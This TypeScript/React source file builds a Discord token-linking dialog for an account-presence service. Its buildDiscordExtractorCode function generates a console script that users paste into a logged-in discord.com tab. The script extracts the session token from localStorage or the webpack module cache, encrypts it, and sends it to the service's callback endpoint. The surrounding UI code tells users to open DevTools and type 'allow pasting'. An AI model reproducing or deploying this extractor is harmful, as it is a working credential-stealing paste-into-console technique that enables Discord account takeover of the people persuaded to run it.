
import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
  type ChangeEvent,
  type DragEvent,
  type FormEvent,
} from "react";
import Image from "@/astra/next/image";
import { AnimatePresence, m } from "framer-motion";
import {
  AlertCircle,
  ArrowRight,
  Check,
  CheckCircle2,
  Copy,
  ExternalLink,
  Eye,
  EyeOff,
  KeyRound,
  Loader2,
  RefreshCw,
  ShieldCheck,
  Sparkles,
  Terminal,
  Upload,
  Users,
  X,
} from "lucide-react";
import {
  isStructurallyValidToken,
  sampleTokenPlaceholder,
  splitTokens,
} from "@/astra/lib/discord-token";
import { addPersonalSlot, bindPersonalToken, refreshTokenWorkspace } from "@/astra/lib/token-workspace";
import { MeilysError } from "@/astra/lib/meilys";
import { readRegistrationDone, slotToAccount, startRegistration } from "@/astra/lib/token-register";
import { cn } from "@/astra/lib/cn";

export interface AddTokenDialogProps {
  open: boolean;
  target: "personal" | "group" | null;
  onClose: () => void;
  onEnterDashboard: (mode: "personal" | "group", id: string) => void;
  onPersonalSynced?: (result: {
    slotId: string;
    account: VerifiedAccountDto;
  }) => void;
  session: {
    id: string;
    username: string;
    globalName: string | null;
    avatarUrl: string;
  };
  personalRemaining: number;
  personalQuota: number;
  personalUsed: number;
  groupRemaining: number;
  groupQuota: number;
  groupUsed: number;
  lang: "vi" | "en";
}

type SyncPhase = "loading" | "ready" | "expired" | "added";
type SyncMethod = "console" | "manual";

type GroupPhase = "input" | "verifying" | "done";

export interface VerifiedAccountDto {
  discordId: string;
  username: string;
  globalName: string | null;
  avatar: string | null;
  avatarUrl: string;
  banner?: string | null;
  bannerUrl?: string | null;
  bannerColor?: string | null;
  premiumType: number | null;
  tokenMask: string;
}

interface CreatedPersonalResult {
  slotId: string;
  account: VerifiedAccountDto;
}

interface BatchVerifyResultRow {
  index: number;
  accepted: boolean;
  discordId?: string;
  username?: string;
  globalName?: string | null;
  avatarUrl?: string;
  tokenMask?: string;
  reason?: "malformed" | "duplicate_in_batch" | "member_cap" | "invalid_token";
}

function buildDiscordExtractorCode(params: {
  state: string;
  aesKeyB64: string;
  callbackUrl: string;
  apiCallbackUrl: string;
}): string {
  const { state, aesKeyB64, callbackUrl, apiCallbackUrl } = params;

  return `(async () => {
  try {
    let t = null;
    try {
      const f = document.createElement("iframe");
      f.style.display = "none";
      document.body.appendChild(f);
      const v = f.contentWindow && f.contentWindow.localStorage && f.contentWindow.localStorage.token;
      f.remove();
      if (v) {
        const p = JSON.parse(v);
        if (typeof p === "string" && p.length > 20) t = p;
      }
    } catch (_) {}
    if (!t) {
      const c = window.webpackChunkdiscord_app || window.webpackChunkdiscordapp;
      if (c) {
        c.push([[Symbol()], {}, (r) => {
          if (r.c) {
            for (const m of Object.values(r.c)) {
              try {
                if (!m.exports || m.exports === window) continue;
                if (m.exports.getToken) t = m.exports.getToken();
                for (const k in m.exports) {
                  const e = m.exports[k];
                  if (e && e.getToken && e[Symbol.toStringTag] !== "IntlMessagesProxy") t = e.getToken();
                }
              } catch (_) {}
              if (t) break;
            }
          }
        }]);
        c.pop();
      }
    }
    if (!t) {
      alert("[dichvudiscord.xyz] Không tìm thấy token. Hãy mở tab discord.com/app đã đăng nhập sẵn, rồi dán script vào Console ngay trên tab đó.");
      return;
    }
    const S = ${JSON.stringify(state)}, K = ${JSON.stringify(aesKeyB64)}, U = ${JSON.stringify(callbackUrl)}, A = ${JSON.stringify(apiCallbackUrl)};
    const rk = Uint8Array.from(atob(K), (x) => x.charCodeAt(0));
    const ck = await crypto.subtle.importKey("raw", rk, "AES-GCM", false, ["encrypt"]);
    const iv = crypto.getRandomValues(new Uint8Array(12));
    const ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-GCM", iv }, ck, new TextEncoder().encode(t)));
    const cb = new Uint8Array(iv.length + ct.length);
    cb.set(iv);
    cb.set(ct, iv.length);
    const b = btoa(String.fromCharCode.apply(null, cb)).replace(/\\+/g, "-").replace(/\\//g, "_").replace(/=+$/, "");
    try {
      const r = await fetch(A, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ state: S, t: b })
      });
      if (r.ok) {
        console.log("%c MEILYS %c Lấy token thành công! Tab MEILYS đã nhận tài khoản.", "background:#10b981;color:#052e16;font-weight:700;padding:2px 6px;border-radius:4px;", "color:#34d399;font-weight:600;");
        return;
      }
    } catch (_) {}
    const u = U + "?state=" + encodeURIComponent(S) + "&t=" + encodeURIComponent(b);
    const a = document.createElement("a");
    a.href = u;
    a.target = "_blank";
    a.rel = "noopener noreferrer";
    document.body.appendChild(a);
    a.click();
    a.remove();
  } catch (e) {
    alert("[dichvudiscord.xyz] Lỗi: {msg}".replace("{msg}", String((e && e.message) || e)));
  }
})();`;
}

function formatMMSS(sec: number): string {
  const safe = Math.max(0, Math.floor(sec));
  const minutes = Math.floor(safe / 60);
  const seconds = safe % 60;
  return `${String(minutes).padStart(2, "0")}:${String(seconds).padStart(2, "0")}`;
}

async function safeCopy(text: string): Promise<boolean> {
  try {
    if (navigator.clipboard && window.isSecureContext) {
      await navigator.clipboard.writeText(text);
      return true;
    }
  } catch {
    // Fallback below when Clipboard API is restricted
  }
  try {
    const ta = document.createElement("textarea");
    ta.value = text;
    ta.setAttribute("readonly", "");
    ta.style.position = "fixed";
    ta.style.top = "-9999px";
    document.body.appendChild(ta);
    ta.select();
    const ok = document.execCommand("copy");
    ta.remove();
    return ok;
  } catch {
    return false;
  }
}

function rejectReasonLabel(
  reason: BatchVerifyResultRow["reason"],
  lang: "vi" | "en"
): string {
  switch (reason) {
    case "malformed":
      return lang === "vi" ? "Sai định dạng token" : "Malformed token";
    case "duplicate_in_batch":
      return lang === "vi" ? "Trùng lặp trong danh sách" : "Duplicate in batch";
    case "member_cap":
      return lang === "vi" ? "Vượt hạn mức nhóm" : "Quota exceeded";
    case "invalid_token":
      return lang === "vi"
        ? "Discord từ chối / hết hạn"
        : "Rejected / expired token";
    default:
      return lang === "vi" ? "Không hợp lệ" : "Invalid";
  }
}

export function AddTokenDialog({
  open,
  target,
  ...rest
}: AddTokenDialogProps) {
  return (
    <AnimatePresence>
      {open && target && (
        <AddTokenDialogContent key={target} target={target} {...rest} />
      )}
    </AnimatePresence>
  );
}

function AddTokenDialogContent({
  target,
  onClose,
  onEnterDashboard,
  onPersonalSynced,
  personalRemaining,
  personalQuota,
  personalUsed,
  groupRemaining,
  groupQuota,
  lang,
}: Omit<AddTokenDialogProps, "open" | "target"> & {
  target: "personal" | "group";
}) {

  // Personal state (Console Auto-Sync + Direct Paste)
  const [method, setMethod] = useState<SyncMethod>("console");
  const [phase, setPhase] = useState<SyncPhase>("loading");
  const [stateToken, setStateToken] = useState("");
  const [aesKeyB64, setAesKeyB64] = useState("");
  const [remaining, setRemaining] = useState(0);
  const [copiedCode, setCopiedCode] = useState(false);
  const [syncError, setSyncError] = useState<string | null>(null);
  const [createdPersonal, setCreatedPersonal] =
    useState<CreatedPersonalResult | null>(null);
  const [celebrationKey, setCelebrationKey] = useState(0);

  const [manualToken, setManualToken] = useState("");
  const [showManualToken, setShowManualToken] = useState(false);
  const [tokenBusy, setTokenBusy] = useState(false);
  const [tokenError, setTokenError] = useState<string | null>(null);

  // Group state (Upload / Paste + Live Discord API Verification)
  const [groupPhase, setGroupPhase] = useState<GroupPhase>("input");
  const [groupName, setGroupName] = useState("");
  const [groupText, setGroupText] = useState("");
  const [fileName, setFileName] = useState<string | null>(null);
  const [fileContent, setFileContent] = useState("");
  const [dragOver, setDragOver] = useState(false);
  const [placeholder, setPlaceholder] = useState("");
  const [groupError, setGroupError] = useState<string | null>(null);
  const [verifyRows] = useState<BatchVerifyResultRow[]>([]);
  const [groupSummary] = useState<{
    accepted: number;
    rejected: number;
  } | null>(null);
  const [createdGroupId] = useState<string | null>(null);
  const [createdGroupTitle] = useState("");

  const pollTimerRef = useRef<number | null>(null);
  const countdownTimerRef = useRef<number | null>(null);
  const initSeqRef = useRef(0);
  const fileInputRef = useRef<HTMLInputElement | null>(null);
  const syncedWhileHiddenRef = useRef(false);
  const handledSyncStateRef = useRef<string | null>(null);

  const clearTimers = useCallback(() => {
    if (pollTimerRef.current !== null) {
      window.clearInterval(pollTimerRef.current);
      pollTimerRef.current = null;
    }
    if (countdownTimerRef.current !== null) {
      window.clearInterval(countdownTimerRef.current);
      countdownTimerRef.current = null;
    }
  }, []);

  const origin =
    typeof window !== "undefined"
      ? window.location.origin
      : "http://localhost:3000";
  const callbackUrl = `${origin}/register/callback`;
  const apiCallbackUrl = `${origin}/api/account/register/callback`;

  const consoleScript = useMemo(() => {
    if (!stateToken || !aesKeyB64) {
      return lang === "vi"
        ? "// Đang khởi tạo phiên đồng bộ mã hóa AES-256-GCM..."
        : "// Initializing AES-256-GCM encrypted sync session...";
    }
    return buildDiscordExtractorCode({
      state: stateToken,
      aesKeyB64,
      callbackUrl,
      apiCallbackUrl,
    });
  }, [stateToken, aesKeyB64, callbackUrl, apiCallbackUrl, lang]);

  const handleSyncedAccount = useCallback(
    async (
      acc: VerifiedAccountDto,
      syncMethod: "script" | "manual",
      syncKey?: string
    ) => {
      if (syncKey && handledSyncStateRef.current === syncKey) return;
      if (syncKey) handledSyncStateRef.current = syncKey;
      if (syncMethod === "script") await refreshTokenWorkspace();

      const slotRes = addPersonalSlot({ discordId: acc.discordId });

      if (!slotRes.ok) {
        clearTimers();
        const msg =
          lang === "vi"
            ? `Đã đạt giới hạn ${personalUsed}/${personalQuota} Token của gói hiện tại.`
            : `Plan limit reached (${personalUsed}/${personalQuota} Tokens).`;
        if (syncKey) handledSyncStateRef.current = null;
        if (syncMethod === "manual") {
          setTokenError(msg);
        } else {
          setSyncError(msg);
          setPhase("expired");
        }
        return;
      }

      clearTimers();
      if (onPersonalSynced) {
        onPersonalSynced({
          slotId: slotRes.slot.id,
          account: acc,
        });
        return;
      }
      syncedWhileHiddenRef.current =
        typeof document !== "undefined" &&
        document.visibilityState !== "visible";
      setCreatedPersonal({
        slotId: slotRes.slot.id,
        account: acc,
      });
      setPhase("added");
    },
    [clearTimers, lang, onPersonalSynced, personalQuota, personalUsed]
  );

  const startPolling = useCallback(
    (state: string, expiresAtIso: string, seq: number) => {
      clearTimers();
      const expiryMs = new Date(expiresAtIso).getTime();

      const updateRem = () => {
        if (seq !== initSeqRef.current) return;
        const left = Math.max(0, Math.floor((expiryMs - Date.now()) / 1000));
        setRemaining(left);
        if (left <= 0) {
          clearTimers();
          setPhase((prev) => (prev === "added" ? prev : "expired"));
        }
      };

      updateRem();
      countdownTimerRef.current = window.setInterval(updateRem, 1000);

      pollTimerRef.current = window.setInterval(async () => {
        if (seq !== initSeqRef.current) return;
        const account = readRegistrationDone(state);
        if (seq === initSeqRef.current && account) {
          void handleSyncedAccount(account, "script", state);
        }
      }, 900);
    },
    [clearTimers, handleSyncedAccount]
  );

  const fetchAndStartSession = useCallback(
    async (seq: number) => {
      try {
        const data = startRegistration();
        if (seq !== initSeqRef.current) return;
        setStateToken(data.state);
        setAesKeyB64(data.aesKeyB64);
        setPhase("ready");
        startPolling(data.state, data.expiresAt, seq);
      } catch (err) {
        if (seq !== initSeqRef.current) return;
        setPhase("expired");
        setSyncError(
          err instanceof Error
            ? err.message
            : lang === "vi"
              ? "Không thể khởi tạo phiên lấy token."
              : "Could not initialize token pairing session."
        );
      }
    },
    [lang, startPolling]
  );

  const handleRefreshSession = useCallback(() => {
    const seq = ++initSeqRef.current;
    clearTimers();
    handledSyncStateRef.current = null;
    syncedWhileHiddenRef.current = false;
    setPhase("loading");
    setCopiedCode(false);
    setSyncError(null);
    void fetchAndStartSession(seq);
  }, [clearTimers, fetchAndStartSession]);

  // Cross-tab instant delivery from /register/callback
  useEffect(() => {
    if (target !== "personal" || !stateToken) return;

    let ch: BroadcastChannel | null = null;
    try {
      ch = new BroadcastChannel("astra_token_sync");
      ch.onmessage = (event: MessageEvent) => {
        const msg = event.data as {
          type?: string;
          state?: string;
          account?: VerifiedAccountDto;
        } | null;
        if (
          msg?.type === "synced" &&
          msg.state === stateToken &&
          msg.account
        ) {
          void handleSyncedAccount(msg.account, "script", stateToken);
        }
      };
    } catch {
      // BroadcastChannel unavailable
    }

    const onStorage = (event: StorageEvent) => {
      if (event.key !== "astra_token_sync_event" || !event.newValue) return;
      try {
        const parsed = JSON.parse(event.newValue) as {
          state?: string;
          account?: VerifiedAccountDto;
        };
        if (parsed.state === stateToken && parsed.account) {
          void handleSyncedAccount(parsed.account, "script", stateToken);
        }
      } catch {
        // Ignore malformed storage payload
      }
    };

    window.addEventListener("storage", onStorage);
    return () => {
      window.removeEventListener("storage", onStorage);
      try {
        ch?.close();
      } catch {
        // Ignore close error
      }
    };
  }, [target, stateToken, handleSyncedAccount]);

  // Replay celebration animation & run instant sync check when user closes sync tab and returns
  useEffect(() => {
    if (target !== "personal") return;

    const handleReturn = () => {
      if (document.visibilityState !== "visible") return;

      if (phase === "added" && syncedWhileHiddenRef.current) {
        syncedWhileHiddenRef.current = false;
        setCelebrationKey((k) => k + 1);
        return;
      }

      if (phase === "ready" && stateToken) {
        const account = readRegistrationDone(stateToken);
        if (account) void handleSyncedAccount(account, "script", stateToken);
      }
    };

    document.addEventListener("visibilitychange", handleReturn);
    window.addEventListener("focus", handleReturn);
    return () => {
      document.removeEventListener("visibilitychange", handleReturn);
      window.removeEventListener("focus", handleReturn);
    };
  }, [target, phase, stateToken, handleSyncedAccount]);

  useEffect(() => {
    if (target !== "personal") {
      const raf = window.requestAnimationFrame(() => {
        setPlaceholder(sampleTokenPlaceholder(Date.now()));
      });
      return () => window.cancelAnimationFrame(raf);
    }

    const seq = ++initSeqRef.current;
    void fetchAndStartSession(seq);

    return () => {
      initSeqRef.current = seq + 1;
      clearTimers();
    };
  }, [target, fetchAndStartSession, clearTimers]);

  useEffect(() => {
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === "Escape") {
        onClose();
      }
    };
    window.addEventListener("keydown", handleKeyDown);
    return () => window.removeEventListener("keydown", handleKeyDown);
  }, [onClose]);

  const handleCopyConsole = async () => {
    if (phase !== "ready") return;
    const ok = await safeCopy(consoleScript);
    if (!ok) {
      setSyncError(
        lang === "vi"
          ? "Trình duyệt chặn tự động copy — hãy bôi đen và nhấn Ctrl+C."
          : "Browser blocked clipboard copy — please select and press Ctrl+C."
      );
      return;
    }
    setSyncError(null);
    setCopiedCode(true);
    window.setTimeout(() => setCopiedCode(false), 2200);
  };

  const handleSubmitManual = async (e: FormEvent) => {
    e.preventDefault();
    const clean = manualToken.trim();
    if (!clean) return;

    setTokenBusy(true);
    setTokenError(null);

    try {
      const slot = await bindPersonalToken(clean);
      await handleSyncedAccount(slotToAccount(slot), "manual");
    } catch (err) {
      setTokenError(
        err instanceof MeilysError && err.message === "quota_exceeded"
          ? lang === "vi"
            ? `Đã đạt giới hạn ${personalUsed}/${personalQuota} Token của gói hiện tại.`
            : `Plan limit reached (${personalUsed}/${personalQuota} Tokens).`
          : err instanceof Error
          ? err.message
          : lang === "vi"
            ? "Không thể kết nối máy chủ xác thực."
            : "Could not reach verification server."
      );
    } finally {
      setTokenBusy(false);
    }
  };

  // Group mode derived values
  const groupInputMode: "none" | "file" | "paste" =
    fileName !== null ? "file" : groupText.length > 0 ? "paste" : "none";
  const rawGroupTokens = groupInputMode === "file" ? fileContent : groupText;
  const candidates = useMemo(() => splitTokens(rawGroupTokens), [rawGroupTokens]);
  const validCount = useMemo(
    () =>
      candidates.filter(
        (c) => c.startsWith("demo-") || isStructurallyValidToken(c)
      ).length,
    [candidates]
  );
  const malformedCount = candidates.length - validCount;

  const ingestFile = useCallback(async (file: File) => {
    const content = await file.text();
    setFileContent(content);
    setFileName(file.name);
    setGroupError(null);
    if (fileInputRef.current) fileInputRef.current.value = "";
  }, []);

  const handleFileInput = async (e: ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (file) await ingestFile(file);
  };

  const handleDrop = async (e: DragEvent<HTMLButtonElement>) => {
    e.preventDefault();
    setDragOver(false);
    const file = e.dataTransfer.files?.[0];
    if (file) await ingestFile(file);
  };

  const clearFile = () => {
    setFileName(null);
    setFileContent("");
    setGroupError(null);
  };

  const handleGroupSubmit = async () => {
    // Meilys has no group workspaces yet: never send a batch of tokens anywhere.
    setGroupError(
      lang === "vi"
        ? "Workspace nhóm chưa hỗ trợ trên Meilys. Hãy thêm từng token cá nhân."
        : "Group workspaces are not available on Meilys yet. Add personal tokens instead."
    );
    return;
  };

  const personalSteps =
    lang === "vi"
      ? [
          {
            step: "01",
            title: "Mở Discord Web",
            desc: "Đăng nhập trên tab discord.com/app.",
          },
          {
            step: "02",
            title: "Mở DevTools Console",
            desc: "Nhấn Ctrl + Shift + J (gõ allow pasting nếu hỏi).",
          },
          {
            step: "03",
            title: "Dán & Nhấn Enter",
            desc: "Token tự mã hóa và đồng bộ thẳng về tab này.",
          },
        ]
      : [
          {
            step: "01",
            title: "Open Discord Web",
            desc: "Sign in on a discord.com/app browser tab.",
          },
          {
            step: "02",
            title: "Open DevTools Console",
            desc: "Press Ctrl + Shift + J (type allow pasting if prompted).",
          },
          {
            step: "03",
            title: "Paste & Press Enter",
            desc: "Token is AES-encrypted and synced back to this tab.",
          },
        ];

  const acceptedRows = verifyRows.filter((r) => r.accepted);
  const rejectedRows = verifyRows.filter((r) => !r.accepted);

  return (
    <m.div
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      exit={{ opacity: 0 }}
      transition={{ duration: 0.2 }}
      className="fixed inset-0 z-50 flex items-center justify-center overflow-y-auto bg-black/80 p-3 backdrop-blur-md sm:p-4"
      onClick={(e) => {
        if (e.target === e.currentTarget) onClose();
      }}
    >
      {target === "personal" ? (
            phase === "added" && createdPersonal ? (
              <m.div
                key={`dialog-personal-added-${celebrationKey}`}
                role="dialog"
                aria-modal="true"
                aria-labelledby="add-token-success-title"
                initial={{ opacity: 0, scale: 0.9, y: 22, filter: "blur(8px)" }}
                animate={{ opacity: 1, scale: 1, y: 0, filter: "blur(0px)" }}
                exit={{ opacity: 0, scale: 0.94, y: 12, filter: "blur(4px)" }}
                transition={{ type: "spring", stiffness: 320, damping: 24 }}
                className="mono-card astra-scrollbar relative max-h-[calc(100dvh-2rem)] w-full max-w-sm overflow-y-auto rounded-[26px] border border-emerald-400/25 bg-[#07080c]/95 p-5 text-white shadow-[0_32px_90px_rgba(0,0,0,0.88),0_0_60px_rgba(16,185,129,0.14),inset_0_1px_0_rgba(255,255,255,0.12)] backdrop-blur-2xl"
              >
                {/* Ambient emerald + white glow aura */}
                <m.div
                  aria-hidden="true"
                  initial={{ opacity: 0, scale: 0.8 }}
                  animate={{ opacity: [0.45, 0.8, 0.45], scale: [1, 1.08, 1] }}
                  transition={{
                    duration: 3.8,
                    repeat: Infinity,
                    ease: "easeInOut",
                  }}
                  className="pointer-events-none absolute -top-24 left-1/2 h-52 w-72 -translate-x-1/2 rounded-full bg-emerald-500/20 blur-3xl"
                />

                <div
                  aria-hidden="true"
                  className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-emerald-400/80 to-transparent"
                />

                <button
                  type="button"
                  aria-label="Close modal"
                  onClick={onClose}
                  className="relative z-10 ml-auto flex rounded-full border border-white/15 bg-white/[0.05] p-1.5 text-zinc-400 transition-colors hover:bg-white/15 hover:text-white"
                >
                  <X className="h-4 w-4" aria-hidden="true" />
                </button>

                <div className="relative z-10 -mt-3 flex flex-col items-center pb-1 text-center">
                  {/* Hero Crest with Sonar Pulse Rings + Radial Sparkle Burst */}
                  <div className="relative flex h-20 w-20 items-center justify-center">
                    <m.span
                      aria-hidden="true"
                      initial={{ scale: 0.7, opacity: 0.7 }}
                      animate={{ scale: 1.9, opacity: 0 }}
                      transition={{ duration: 1.15, ease: "easeOut" }}
                      className="absolute h-14 w-14 rounded-full border border-emerald-400/60"
                    />
                    <m.span
                      aria-hidden="true"
                      initial={{ scale: 0.7, opacity: 0.55 }}
                      animate={{ scale: 2.15, opacity: 0 }}
                      transition={{
                        duration: 1.35,
                        delay: 0.16,
                        ease: "easeOut",
                      }}
                      className="absolute h-14 w-14 rounded-full border border-white/35"
                    />

                    {[0, 45, 90, 135, 180, 225, 270, 315].map((deg, idx) => {
                      const rad = (deg * Math.PI) / 180;
                      const tx = Math.round(Math.cos(rad) * 38);
                      const ty = Math.round(Math.sin(rad) * 38);
                      return (
                        <m.span
                          key={deg}
                          aria-hidden="true"
                          initial={{ x: 0, y: 0, scale: 0, opacity: 1 }}
                          animate={{ x: tx, y: ty, scale: [0, 1.2, 0], opacity: [1, 1, 0] }}
                          transition={{
                            duration: 0.75,
                            delay: 0.08 + idx * 0.025,
                            ease: "easeOut",
                          }}
                          className={cn(
                            "absolute h-1.5 w-1.5 rounded-full",
                            idx % 2 === 0 ? "bg-emerald-400" : "bg-white"
                          )}
                        />
                      );
                    })}

                    <m.div
                      initial={{ scale: 0.55, opacity: 0, rotate: -14 }}
                      animate={{ scale: 1, opacity: 1, rotate: 0 }}
                      transition={{
                        type: "spring",
                        stiffness: 380,
                        damping: 20,
                      }}
                      className="relative flex h-16 w-16 items-center justify-center rounded-full border border-emerald-400/45 bg-gradient-to-b from-emerald-400/25 to-emerald-600/10 text-emerald-300 shadow-[0_0_36px_rgba(16,185,129,0.32)]"
                    >
                      <svg
                        viewBox="0 0 24 24"
                        className="h-8 w-8"
                        fill="none"
                        aria-hidden="true"
                      >
                        <m.path
                          d="M5 13l4 4L19 7"
                          stroke="currentColor"
                          strokeWidth={2.5}
                          strokeLinecap="round"
                          strokeLinejoin="round"
                          initial={{ pathLength: 0 }}
                          animate={{ pathLength: 1 }}
                          transition={{
                            duration: 0.45,
                            delay: 0.14,
                            ease: "easeOut",
                          }}
                        />
                      </svg>
                    </m.div>
                  </div>

                  <m.div
                    initial={{ opacity: 0, y: 8 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.12, duration: 0.28 }}
                    className="mt-1 inline-flex items-center gap-1.5 rounded-full border border-emerald-500/35 bg-emerald-500/12 px-3 py-0.5 text-[10px] font-semibold tracking-wider text-emerald-300 uppercase"
                  >
                    <Sparkles className="h-3 w-3" aria-hidden="true" />
                    <span>MEILYS · SYNCED</span>
                  </m.div>

                  <m.h2
                    id="add-token-success-title"
                    initial={{ opacity: 0, y: 10, filter: "blur(4px)" }}
                    animate={{ opacity: 1, y: 0, filter: "blur(0px)" }}
                    transition={{
                      type: "spring",
                      stiffness: 320,
                      damping: 26,
                      delay: 0.15,
                    }}
                    className="mt-3 text-xl font-bold tracking-tight text-white"
                  >
                    {lang === "vi"
                      ? "Đồng bộ token thành công!"
                      : "Token Synced Successfully!"}
                  </m.h2>

                  <m.p
                    initial={{ opacity: 0, y: 8 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.2, duration: 0.28 }}
                    className="mt-1 max-w-xs text-xs leading-relaxed text-zinc-400"
                  >
                    {lang === "vi"
                      ? "Tài khoản Discord đã liên kết an toàn và sẵn sàng chạy Presence 24/7."
                      : "Discord account linked securely and ready for 24/7 Presence."}
                  </m.p>

                  {/* Showcase Account Card with Rotating Avatar Halo + Light Sweep Sheen */}
                  <m.div
                    initial={{
                      opacity: 0,
                      y: 16,
                      scale: 0.95,
                      filter: "blur(6px)",
                    }}
                    animate={{
                      opacity: 1,
                      y: 0,
                      scale: 1,
                      filter: "blur(0px)",
                    }}
                    transition={{
                      type: "spring",
                      stiffness: 300,
                      damping: 24,
                      delay: 0.22,
                    }}
                    className="relative mt-5 flex w-full items-center gap-3.5 overflow-hidden rounded-2xl border border-white/15 bg-gradient-to-br from-[#141720] via-[#101219] to-[#0c0d12] p-4 text-left shadow-[inset_0_1px_0_rgba(255,255,255,0.08)]"
                  >
                    {/* Subtle horizontal light sweep */}
                    <m.div
                      aria-hidden="true"
                      initial={{ x: "-120%" }}
                      animate={{ x: "220%" }}
                      transition={{
                        duration: 1.4,
                        delay: 0.45,
                        repeat: Infinity,
                        repeatDelay: 3.4,
                        ease: "easeInOut",
                      }}
                      className="pointer-events-none absolute inset-y-0 left-0 w-1/2 -skew-x-12 bg-gradient-to-r from-transparent via-white/[0.08] to-transparent"
                    />

                    {/* Avatar with rotating gradient halo + pulsing Discord online dot */}
                    <div className="relative flex h-14 w-14 shrink-0 items-center justify-center">
                      <m.div
                        aria-hidden="true"
                        animate={{ rotate: 360 }}
                        transition={{
                          duration: 8,
                          repeat: Infinity,
                          ease: "linear",
                        }}
                        className="absolute inset-0 rounded-full bg-gradient-to-tr from-emerald-400 via-white/70 to-emerald-500/20 p-[2px]"
                      >
                        <div className="h-full w-full rounded-full bg-[#101219]" />
                      </m.div>

                      <div className="relative h-12 w-12 overflow-hidden rounded-full bg-zinc-900">
                        <Image
                          src={createdPersonal.account.avatarUrl}
                          alt={
                            createdPersonal.account.globalName ||
                            createdPersonal.account.username
                          }
                          width={48}
                          height={48}
                          unoptimized={createdPersonal.account.avatarUrl.includes(
                            ".gif"
                          )}
                          className="h-full w-full rounded-full object-cover"
                        />
                      </div>

                      <span className="absolute right-0 bottom-0 flex h-3.5 w-3.5 items-center justify-center rounded-full border-2 border-[#101219] bg-emerald-400">
                        <span className="h-full w-full animate-ping rounded-full bg-emerald-400 opacity-60" />
                      </span>
                    </div>

                    <div className="relative min-w-0 flex-1">
                      <p className="truncate text-base font-bold tracking-tight text-white">
                        {createdPersonal.account.globalName ||
                          createdPersonal.account.username}
                      </p>
                      <p className="truncate font-mono text-xs font-medium text-emerald-300">
                        @{createdPersonal.account.username}
                      </p>
                      <p className="mt-0.5 truncate font-mono text-[10px] text-zinc-400">
                        Cloud 24/7 · {createdPersonal.account.discordId}
                      </p>
                    </div>

                    <span className="relative inline-flex shrink-0 items-center gap-1.5 rounded-full border border-emerald-500/35 bg-emerald-500/12 px-2.5 py-1 font-mono text-[10px] font-semibold text-emerald-300">
                      <span className="h-1.5 w-1.5 animate-pulse rounded-full bg-emerald-400" />
                      <span>{lang === "vi" ? "Sẵn sàng" : "READY"}</span>
                    </span>
                  </m.div>

                  <m.div
                    initial={{ opacity: 0, y: 12 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.3, duration: 0.3 }}
                    className="mt-5 flex w-full flex-col gap-2"
                  >
                    <m.button
                      type="button"
                      whileHover={{ scale: 1.015 }}
                      whileTap={{ scale: 0.985 }}
                      onClick={() =>
                        onEnterDashboard("personal", createdPersonal.slotId)
                      }
                      className="group relative inline-flex h-10 w-full items-center justify-center gap-2 overflow-hidden rounded-full bg-white px-5 text-xs font-semibold text-[#050505] shadow-[0_0_28px_rgba(255,255,255,0.22)] transition-colors hover:bg-zinc-200"
                    >
                      <span
                        aria-hidden="true"
                        className="animate-btn-shimmer pointer-events-none absolute inset-y-0 left-0 w-1/3 bg-gradient-to-r from-transparent via-black/15 to-transparent opacity-0 group-hover:opacity-100"
                      />
                      <span className="relative z-10">
                        {lang === "vi"
                          ? "Tiếp tục vào Dashboard"
                          : "Continue to Dashboard"}
                      </span>
                      <ArrowRight
                        className="relative z-10 h-3.5 w-3.5 transition-transform group-hover:translate-x-0.5"
                        aria-hidden="true"
                      />
                    </m.button>

                    <button
                      type="button"
                      onClick={onClose}
                      className="inline-flex h-9 w-full items-center justify-center rounded-full border border-white/15 bg-white/[0.04] px-4 text-xs font-medium text-zinc-300 transition-colors hover:bg-white/[0.09] hover:text-white"
                    >
                      {lang === "vi" ? "Đóng" : "Close"}
                    </button>
                  </m.div>
                </div>
              </m.div>
            ) : (
              <m.div
                key="dialog-personal-form"
                role="dialog"
                aria-modal="true"
                aria-labelledby="add-token-modal-title"
                initial={{ opacity: 0, scale: 0.94, y: 18, filter: "blur(6px)" }}
                animate={{ opacity: 1, scale: 1, y: 0, filter: "blur(0px)" }}
                exit={{ opacity: 0, scale: 0.94, y: 12, filter: "blur(4px)" }}
                transition={{ type: "spring", stiffness: 340, damping: 28 }}
                className="mono-card relative flex max-h-[calc(100dvh-2rem)] w-full max-w-xl flex-col overflow-hidden rounded-[26px] border border-white/15 bg-[#07080c]/95 text-white shadow-[0_28px_80px_rgba(0,0,0,0.88),inset_0_1px_0_rgba(255,255,255,0.08)] backdrop-blur-2xl"
              >
                <div
                  aria-hidden="true"
                  className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-white/80 to-transparent"
                />

                {/* Header */}
                <div className="shrink-0 border-b border-white/[0.08] bg-[#090a0e]/90 px-5 py-3.5">
                  <div className="flex items-start justify-between gap-2.5">
                    <div className="min-w-0 flex-1 pr-2">
                      <div className="flex flex-wrap items-center gap-2">
                        <h2
                          id="add-token-modal-title"
                          className="text-base font-bold tracking-tight text-white"
                        >
                          {lang === "vi"
                            ? "Kết nối tài khoản Discord"
                            : "Connect Discord Account"}
                        </h2>

                        <span
                          className={cn(
                            "inline-flex items-center gap-1.5 rounded-full border px-2 py-0.5 font-mono text-[10px] font-medium tabular-nums",
                            phase === "expired"
                              ? "border-amber-500/35 bg-amber-500/10 text-amber-300"
                              : "border-emerald-500/30 bg-emerald-500/10 text-emerald-300"
                          )}
                        >
                          <span
                            className={cn(
                              "h-1.5 w-1.5 rounded-full",
                              phase === "expired"
                                ? "bg-amber-400"
                                : "animate-pulse bg-emerald-400"
                            )}
                          />
                          {phase === "ready"
                            ? `AES-256-GCM · ${formatMMSS(remaining)}`
                            : phase === "expired"
                              ? lang === "vi"
                                ? "PHIÊN HẾT HẠN"
                                : "SESSION EXPIRED"
                              : lang === "vi"
                                ? "ĐANG KHỞI TẠO..."
                                : "INITIALIZING..."}
                        </span>

